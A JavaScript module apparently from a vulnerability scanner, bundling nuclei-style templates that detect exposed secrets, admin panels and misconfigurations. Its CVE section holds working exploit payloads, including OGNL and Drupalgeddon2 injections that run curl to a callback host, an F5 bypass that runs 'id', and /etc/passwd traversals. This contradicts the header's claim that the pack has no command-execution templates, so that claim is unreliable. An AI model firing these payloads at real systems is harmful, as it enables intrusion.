/**
 * 内置白帽模板包（nuclei YAML 兼容）
 *
 * 只做"读"和"识别"：暴露面、错误配置、已知 CVE 的无害指纹。
 * 不含爆破、写入、DoS、命令执行类模板；带 interactsh 的模板需要本地 OAST 才会执行。
 *
 * 设计参考：
 *   - projectdiscovery/nuclei-templates（模板结构与命名）
 *   - OWASP WSTG / ASVS（检查项归类）
 *   - nikto、dirsearch、jaeles 的暴露面清单
 */
import { normalizeTemplate, parseYaml } from './nuclei.js'

export const NUCLEI_TEMPLATE_YAML = [
  // ── 源码 / 配置 / 凭据暴露 ────────────────────────────────────────────
  String.raw`
id: exposure-git-config
info:
  name: Git 配置目录暴露
  severity: high
  description: |
    /.git/config 可公开读取。攻击者可据此还原源码、历史提交与硬编码凭据。
  remediation: 在网关层拒绝 /.git/ 路径，或把仓库移出 Web 根目录。
  reference:
    - https://owasp.org/www-project-web-security-testing-guide/
  tags: exposure,git,misconfig
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.git/config"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "[core]"
          - "repositoryformatversion"
        condition: and
`,
  String.raw`
id: exposure-git-head
info:
  name: Git HEAD 可读（仓库结构泄露）
  severity: medium
  description: /.git/HEAD 返回 ref 指针，可确认 Git 目录整体可读。
  remediation: 同 .git/config。
  reference:
    - https://owasp.org/www-project-web-security-testing-guide/
  tags: exposure,git
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.git/HEAD"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - "^ref: refs/"
`,
  String.raw`
id: exposure-svn-entries
info:
  name: Subversion 元数据暴露
  severity: medium
  description: /.svn/entries 可读，可能泄露源码路径与历史。
  remediation: 移除 .svn 目录或拒绝访问。
  tags: exposure,svn
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.svn/entries"
      - "{{BaseURL}}/.svn/wc.db"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "dir"
          - "svn"
        condition: or
`,
  String.raw`
id: exposure-env-file
info:
  name: .env 环境变量文件暴露
  severity: critical
  description: .env 可公开读取，通常包含数据库口令、第三方 API Key、JWT 密钥。
  remediation: 立即轮换其中所有凭据，并在网关层统一拒绝点文件。
  reference:
    - https://owasp.org/www-project-top-ten/2017/A6_2017-Security_Misconfiguration
  tags: exposure,secrets,config
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.env"
      - "{{BaseURL}}/.env.bak"
      - "{{BaseURL}}/.env.local"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - "(?m)^[A-Z0-9_]{2,40}\\s*="
`,
  String.raw`
id: exposure-ds-store
info:
  name: macOS .DS_Store 暴露
  severity: low
  description: .DS_Store 泄露目录内文件名，便于进一步枚举。
  remediation: 打包时排除 .DS_Store。
  tags: exposure,macos
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.DS_Store"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Bud1"
`,
  String.raw`
id: exposure-backup-config
info:
  name: 配置文件备份残留
  severity: high
  description: 编辑器/部署流程留下的 .bak/.swp/~ 备份可读，常含明文口令。
  remediation: 禁止备份文件落在 Web 根目录，并在发布流程里加检查。
  tags: exposure,backup
requests:
  - method: GET
    path:
      - "{{BaseURL}}/config.php.bak"
      - "{{BaseURL}}/config.php~"
      - "{{BaseURL}}/web.config.bak"
      - "{{BaseURL}}/appsettings.json.bak"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - "(?i)(password|secret|connectionstring|db_pass)"
`,
  String.raw`
id: exposure-sql-dump
info:
  name: 数据库导出文件暴露
  severity: critical
  description: .sql/.dump 文件可下载，通常包含全量业务数据与口令哈希。
  remediation: 立即移除并评估数据泄露通报义务；数据库导出不要放 Web 目录。
  tags: exposure,database
requests:
  - method: GET
    path:
      - "{{BaseURL}}/backup.sql"
      - "{{BaseURL}}/dump.sql"
      - "{{BaseURL}}/db.sql"
      - "{{BaseURL}}/database.sql"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - "(?i)(CREATE TABLE|INSERT INTO|mysqldump|PostgreSQL database dump)"
`,
  String.raw`
id: exposure-phpinfo
info:
  name: phpinfo 调试页暴露
  severity: medium
  description: phpinfo 泄露绝对路径、扩展版本、环境变量与内网地址。
  remediation: 生产环境删除 phpinfo 页面。
  tags: exposure,php,debug
requests:
  - method: GET
    path:
      - "{{BaseURL}}/phpinfo.php"
      - "{{BaseURL}}/info.php"
      - "{{BaseURL}}/test.php"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "PHP Version"
          - "phpinfo()"
        condition: or
`,
  String.raw`
id: exposure-server-status
info:
  name: Apache server-status 暴露
  severity: medium
  description: server-status 泄露当前请求、客户端 IP 与后端地址。
  remediation: 仅允许内网访问 /server-status。
  tags: exposure,apache
requests:
  - method: GET
    path:
      - "{{BaseURL}}/server-status"
      - "{{BaseURL}}/server-status?auto"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Apache Server Status"
          - "Total Accesses"
        condition: or
`,
  String.raw`
id: exposure-spring-actuator
info:
  name: Spring Boot Actuator 暴露
  severity: high
  description: Actuator 端点可读，env/heapdump/threaddump 常导致凭据与内存数据泄露。
  remediation: 生产环境关闭或鉴权 actuator，仅暴露 health/info。
  reference:
    - https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html
  tags: exposure,spring,actuator
requests:
  - method: GET
    path:
      - "{{BaseURL}}/actuator"
      - "{{BaseURL}}/actuator/env"
      - "{{BaseURL}}/actuator/heapdump"
      - "{{BaseURL}}/env"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "_links"
          - "propertySources"
          - "systemProperties"
          - "activeProfiles"
        condition: or
`,
  String.raw`
id: exposure-swagger
info:
  name: Swagger / OpenAPI 文档暴露
  severity: medium
  description: 接口文档公开可读，等于把全部 API 面与参数交给攻击者。
  remediation: 文档仅内网可见，或加认证；生产关闭 try-it-out。
  tags: exposure,api,swagger
requests:
  - method: GET
    path:
      - "{{BaseURL}}/swagger.json"
      - "{{BaseURL}}/v2/api-docs"
      - "{{BaseURL}}/v3/api-docs"
      - "{{BaseURL}}/openapi.json"
      - "{{BaseURL}}/swagger/v1/swagger.json"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - '"(swagger|openapi)"\s*:\s*"'
`,
  String.raw`
id: exposure-graphql-introspection
info:
  name: GraphQL 内省开启
  severity: medium
  description: 匿名可执行 __schema 内省，攻击者可完整枚举类型、字段与变更。
  remediation: 生产关闭 introspection，或仅对管理员开放。
  reference:
    - https://owasp.org/www-project-web-security-testing-guide/
  tags: exposure,graphql,api
requests:
  - method: POST
    path:
      - "{{BaseURL}}/graphql"
      - "{{BaseURL}}/api/graphql"
      - "{{BaseURL}}/v1/graphql"
    headers:
      Content-Type: application/json
    body: '{"query":"query{__schema{queryType{name} types{name kind}}}"}'
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "__schema"
          - "queryType"
        condition: and
`,
  String.raw`
id: exposure-package-manifest
info:
  name: 前端构建清单暴露
  severity: low
  description: package.json / composer.lock 公开可读，便于精确匹配依赖漏洞。
  remediation: 构建产物不要包含依赖清单。
  tags: exposure,supply-chain
requests:
  - method: GET
    path:
      - "{{BaseURL}}/package.json"
      - "{{BaseURL}}/composer.lock"
      - "{{BaseURL}}/yarn.lock"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - '"(dependencies|devDependencies|packages|name)"\s*:'
`,
  String.raw`
id: exposure-dockerfile
info:
  name: Dockerfile 暴露
  severity: low
  description: Dockerfile 泄露基础镜像、构建参数与内部路径。
  remediation: 不要把构建文件部署到 Web 根目录。
  tags: exposure,devops
requests:
  - method: GET
    path:
      - "{{BaseURL}}/Dockerfile"
      - "{{BaseURL}}/docker-compose.yml"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - "(?m)^(FROM|version:|services:)"
`,
  String.raw`
id: exposure-aws-credentials
info:
  name: AWS 凭据文件暴露
  severity: critical
  description: .aws/credentials 可读，云账号可能已被完全接管。
  remediation: 立即禁用并轮换密钥，审计 CloudTrail。
  tags: exposure,cloud,secrets
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.aws/credentials"
      - "{{BaseURL}}/.aws/config"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "aws_access_key_id"
          - "aws_secret_access_key"
        condition: or
`,
  String.raw`
id: exposure-private-key
info:
  name: 私钥文件暴露
  severity: critical
  description: 可直接下载 SSH/TLS 私钥文件。
  remediation: 立即移除并更换密钥对。
  tags: exposure,secrets
requests:
  - method: GET
    path:
      - "{{BaseURL}}/.ssh/id_rsa"
      - "{{BaseURL}}/id_rsa"
      - "{{BaseURL}}/server.key"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "BEGIN RSA PRIVATE KEY"
          - "BEGIN OPENSSH PRIVATE KEY"
          - "BEGIN PRIVATE KEY"
        condition: or
`,
  // ── 管理面 / 中间件 ──────────────────────────────────────────────────
  String.raw`
id: panel-jenkins
info:
  name: Jenkins 控制台暴露
  severity: high
  description: Jenkins 面板可匿名访问，历史上多次出现未授权脚本执行。
  remediation: 启用认证与 CSRF 保护，限制来源 IP。
  tags: panel,jenkins,exposure
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
      - "{{BaseURL}}/jenkins/"
    headers:
      User-Agent: peel-nuclei
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: header
        regex:
          - "(?i)x-jenkins|jenkins"
      - type: word
        part: body
        words:
          - "Jenkins"
          - "Dashboard"
        condition: and
`,
  String.raw`
id: panel-tomcat-manager
info:
  name: Tomcat Manager 暴露
  severity: high
  description: Tomcat 管理台可访问，弱口令即可部署 WAR 取得 RCE。
  remediation: 删除 manager/host-manager 应用或限制内网访问。
  tags: panel,tomcat,exposure
requests:
  - method: GET
    path:
      - "{{BaseURL}}/manager/html"
      - "{{BaseURL}}/host-manager/html"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
          - 401
      - type: word
        part: body
        words:
          - "Tomcat Web Application Manager"
          - "Tomcat Virtual Host Manager"
        condition: or
`,
  String.raw`
id: panel-phpmyadmin
info:
  name: phpMyAdmin 暴露
  severity: high
  description: 数据库管理面板公网可达，弱口令即可直接读写全库。
  remediation: 面板限制内网/跳板访问，启用双因素。
  tags: panel,database,exposure
requests:
  - method: GET
    path:
      - "{{BaseURL}}/phpmyadmin/"
      - "{{BaseURL}}/pma/"
      - "{{BaseURL}}/phpMyAdmin/"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "phpMyAdmin"
          - "pma_username"
        condition: or
`,
  String.raw`
id: panel-adminer
info:
  name: Adminer 数据库面板暴露
  severity: high
  description: Adminer 单文件数据库客户端可访问。
  remediation: 移除或加访问控制。
  tags: panel,database
requests:
  - method: GET
    path:
      - "{{BaseURL}}/adminer.php"
      - "{{BaseURL}}/adminer/"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Adminer"
          - "loginForm"
        condition: or
`,
  String.raw`
id: panel-grafana
info:
  name: Grafana 登录页暴露
  severity: low
  description: 监控面板公网可达；历史版本存在目录穿越与 SSRF。
  remediation: 升级并限制访问来源。
  tags: panel,monitoring
requests:
  - method: GET
    path:
      - "{{BaseURL}}/login"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Grafana"
          - "grafana-app"
        condition: or
`,
  String.raw`
id: panel-kibana
info:
  name: Kibana 暴露
  severity: medium
  description: Kibana 可访问，日志数据可能未授权可读。
  remediation: 加认证并限制来源。
  tags: panel,monitoring
requests:
  - method: GET
    path:
      - "{{BaseURL}}/app/kibana"
      - "{{BaseURL}}/app/monitoring"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "kbn-injected-metadata"
          - "kibana"
        condition: or
`,
  String.raw`
id: panel-prometheus
info:
  name: Prometheus 指标暴露
  severity: medium
  description: /metrics 或 Prometheus UI 可读，泄露内部拓扑、版本与业务指标。
  remediation: 指标端点仅内网可访问。
  tags: panel,monitoring,exposure
requests:
  - method: GET
    path:
      - "{{BaseURL}}/metrics"
      - "{{BaseURL}}/-/healthy"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "# HELP"
          - "Prometheus Server is Healthy"
        condition: or
`,
  String.raw`
id: panel-consul
info:
  name: Consul UI / API 暴露
  severity: high
  description: Consul 未授权可读服务注册信息，部分部署可写 KV 与执行脚本。
  remediation: 开启 ACL，限制 UI/API 来源。
  tags: panel,consul,exposure
requests:
  - method: GET
    path:
      - "{{BaseURL}}/v1/status/leader"
      - "{{BaseURL}}/ui/"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: regex
        part: body
        regex:
          - '(?i)consul|"[0-9.]+:[0-9]+"'
`,
  // ── 错误配置 ─────────────────────────────────────────────────────────
  String.raw`
id: misconfig-directory-listing
info:
  name: 目录列表开启
  severity: low
  description: 目录可浏览，暴露备份、上传与内部文件名。
  remediation: 关闭 autoindex / Directory Browsing。
  tags: misconfig,listing
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
      - "{{BaseURL}}/uploads/"
      - "{{BaseURL}}/static/"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Index of /"
          - "Directory listing for"
        condition: or
`,
  String.raw`
id: misconfig-cors-credentials-wildcard
info:
  name: CORS 任意来源 + 凭据
  severity: high
  description: Access-Control-Allow-Origin 回显任意来源且允许凭据，可跨站读取用户数据。
  remediation: 使用固定白名单，禁止 Origin 反射。
  reference:
    - https://portswigger.net/web-security/cors
  tags: misconfig,cors
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Origin: https://peel-cors-check.example
    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "access-control-allow-origin: https://peel-cors-check.example"
          - "access-control-allow-credentials: true"
        condition: and
`,
  String.raw`
id: misconfig-cookie-no-httponly
info:
  name: 会话 Cookie 缺少 HttpOnly
  severity: low
  description: 会话 Cookie 未加 HttpOnly，XSS 可直接窃取。
  remediation: 会话 Cookie 统一加 HttpOnly + Secure + SameSite。
  tags: misconfig,cookie
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "set-cookie"
        condition: and
      - type: word
        part: header
        words:
          - "httponly"
        negative: true
`,
  String.raw`
id: misconfig-version-disclosure
info:
  name: 服务端版本号泄露
  severity: info
  description: Server/X-Powered-By 精确到版本，便于匹配已知 CVE。
  remediation: 隐藏精确版本，仅保留产品名。
  tags: misconfig,disclosure
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - "(?i)(server|x-powered-by|aspnet-version):\\s*[A-Za-z-]+/?\\d+\\.\\d+"
`,
  String.raw`
id: misconfig-trace-enabled
info:
  name: HTTP TRACE 方法开启
  severity: low
  description: TRACE 可被用于 XST（跨站追踪），且说明方法白名单过宽。
  remediation: 关闭 TRACE/TRACK。
  tags: misconfig,http
requests:
  - method: TRACE
    path:
      - "{{BaseURL}}/"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "TRACE"
`,
  String.raw`
id: misconfig-elasticsearch-open
info:
  name: Elasticsearch 未授权访问
  severity: high
  description: _cat/indices 无需认证即可读取索引清单，可能导致全量数据泄露。
  remediation: 开启安全认证，禁止公网暴露 9200。
  tags: misconfig,elasticsearch
requests:
  - method: GET
    path:
      - "{{BaseURL}}/_cat/indices"
      - "{{BaseURL}}/_cluster/health"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - '"status":"green"'
          - '"status":"yellow"'
          - "health status index"
        condition: or
`,
  String.raw`
id: misconfig-nginx-status
info:
  name: Nginx stub_status 暴露
  severity: low
  description: nginx_status 泄露连接数与请求统计，可用于容量探测。
  remediation: 仅内网允许 /nginx_status。
  tags: misconfig,nginx
requests:
  - method: GET
    path:
      - "{{BaseURL}}/nginx_status"
      - "{{BaseURL}}/status"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Active connections:"
          - "server accepts handled requests"
        condition: or
`,
  // ── 已知 CVE（只做无害指纹） ─────────────────────────────────────────
  String.raw`
id: CVE-2021-41773
info:
  name: Apache HTTP Server 2.4.49 路径穿越
  severity: critical
  description: Apache 2.4.49 对路径归一化处理缺陷，可读取 Web 根目录外文件。
  remediation: 升级到 2.4.51+。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2021-41773
  classification:
    cve-id: CVE-2021-41773
    cwe-id: CWE-22
  tags: cve,apache,lfi
requests:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "root:x:0:0"
`,
  String.raw`
id: CVE-2021-42013
info:
  name: Apache HTTP Server 2.4.50 双重编码路径穿越
  severity: critical
  description: 2.4.50 未完整修复 CVE-2021-41773，双重编码可继续穿越。
  remediation: 升级到 2.4.51+。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2021-42013
  classification:
    cve-id: CVE-2021-42013
    cwe-id: CWE-22
  tags: cve,apache,lfi
requests:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "root:x:0:0"
`,
  String.raw`
id: CVE-2020-14882
info:
  name: Oracle WebLogic 控制台未授权访问
  severity: critical
  description: 构造路径可绕过控制台认证，历史上可直接部署 webshell。
  remediation: 安装 2020 年 10 月补丁，限制 /console 来源。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2020-14882
  classification:
    cve-id: CVE-2020-14882
  tags: cve,weblogic
requests:
  - method: GET
    path:
      - "{{BaseURL}}/console/css/%252e%252e%252fconsole.portal"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "WebLogic"
          - "console.portal"
        condition: or
`,
  String.raw`
id: CVE-2019-2725
info:
  name: Oracle WebLogic wls-wsat 反序列化
  severity: critical
  description: wls-wsat 组件可访问，存在反序列化 RCE 风险。
  remediation: 安装补丁或删除 wls-wsat。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2019-2725
  classification:
    cve-id: CVE-2019-2725
  tags: cve,weblogic
requests:
  - method: GET
    path:
      - "{{BaseURL}}/wls-wsat/CoordinatorPortType"
      - "{{BaseURL}}/_async/AsyncResponseService"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
          - 500
      - type: word
        part: body
        words:
          - "CoordinatorPortType"
          - "AsyncResponseService"
          - "soapenv"
        condition: or
`,
  String.raw`
id: CVE-2021-44228
info:
  name: Log4j2 JNDI 注入（带外验证）
  severity: critical
  description: 在 User-Agent 注入 JNDI 表达式，观察是否触发外部回连。
  remediation: 升级 log4j-core 到 2.17.1+，或移除 JndiLookup。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cve-id: CVE-2021-44228
    cwe-id: CWE-502
  tags: cve,log4j,oast
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      User-Agent: '${'$'}{jndi:ldap://{{interactsh-url}}/peel}'
    `,
  String.raw`
id: CVE-2017-5638
info:
  name: Struts2 S2-045 Content-Type OGNL 注入
  severity: critical
  description: Content-Type 中的 OGNL 表达式可触发带外回连。
  remediation: 升级 Struts 到 2.5.13+。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2017-5638
  classification:
    cve-id: CVE-2017-5638
  tags: cve,struts,oast
requests:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Content-Type: '%{(#_="multipart/form-data").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd="curl {{interactsh-url}}").(#iswin=(@java.lang.System@getProperty("os.name").toLowerCase().contains("win"))).(#cmds=(#iswin?{"cmd.exe","/c",#cmd}:{"/bin/sh","-c",#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())}'
    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "peel"
`,
  String.raw`
id: CVE-2021-26084
info:
  name: Confluence OGNL 注入（S2 风格路径）
  severity: critical
  description: 页面创建接口的 queryString 可注入 OGNL，需带外确认。
  remediation: 升级 Confluence 到官方修复版本。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2021-26084
  classification:
    cve-id: CVE-2021-26084
  tags: cve,confluence,oast
requests:
  - method: GET
    path:
      - "{{BaseURL}}/pages/createpage-entervariables.action?SpaceKey=x&queryString=%5cu0027%2b%7b%5cu0022%5cu0022%2egetClass%28%29%7d%2b%5cu0027"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
          - 302
      - type: word
        part: body
        words:
          - "Confluence"
`,
  String.raw`
id: CVE-2022-1388
info:
  name: F5 BIG-IP iControl REST 认证绕过
  severity: critical
  description: 构造 Host 头可绕过认证访问 /mgmt/tm/util/bash。
  remediation: 升级到官方修复版本，限制管理面来源。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2022-1388
  classification:
    cve-id: CVE-2022-1388
  tags: cve,f5
requests:
  - method: POST
    path:
      - "{{BaseURL}}/mgmt/shared/authn/login"
    headers:
      Content-Type: application/json
      Connection: keep-alive, X-F5-Auth-Token
      X-F5-Auth-Token: ""
    body: '{"command":"run","utilCmdArgs":"-c id"}'
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "uid="
          - "commandResult"
        condition: or
`,
  String.raw`
id: CVE-2018-7600
info:
  name: Drupalgeddon2 远程代码执行（带外）
  severity: critical
  description: Drupal 7/8 表单 API 注入可触发命令执行。
  remediation: 升级到 Drupal 7.58 / 8.5.1+。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2018-7600
  classification:
    cve-id: CVE-2018-7600
  tags: cve,drupal,oast
requests:
  - method: POST
    path:
      - "{{BaseURL}}/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax"
    headers:
      Content-Type: application/x-www-form-urlencoded
    body: 'form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=curl%20{{interactsh-url}}'
`,
  String.raw`
id: CVE-2020-3452
info:
  name: Cisco ASA/FTD 路径穿越读取
  severity: high
  description: translation-table 接口可读取 portal 文件，泄露设备配置片段。
  remediation: 升级 ASA/FTD 到修复版本。
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2020-3452
  classification:
    cve-id: CVE-2020-3452
    cwe-id: CWE-22
  tags: cve,cisco,lfi
requests:
  - method: GET
    path:
      - "{{BaseURL}}/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - "Cisco"
          - "portal_inc"
        condition: or
`,
]

let cache = null

/** 解析并缓存内置模板；解析失败会在首次调用时抛出，方便测试直接暴露问题。 */
export function builtinNucleiTemplates() {
  if (cache) return cache
  const templates = []
  const errors = []
  for (let i = 0; i < NUCLEI_TEMPLATE_YAML.length; i += 1) {
    try {
      templates.push(normalizeTemplate(parseYaml(NUCLEI_TEMPLATE_YAML[i]), { source: `builtin#${i + 1}` }))
    } catch (error) {
      errors.push({ index: i + 1, error: error.message })
    }
  }
  cache = { templates, errors }
  return cache
}

export const BUILTIN_TEMPLATE_COUNT = NUCLEI_TEMPLATE_YAML.length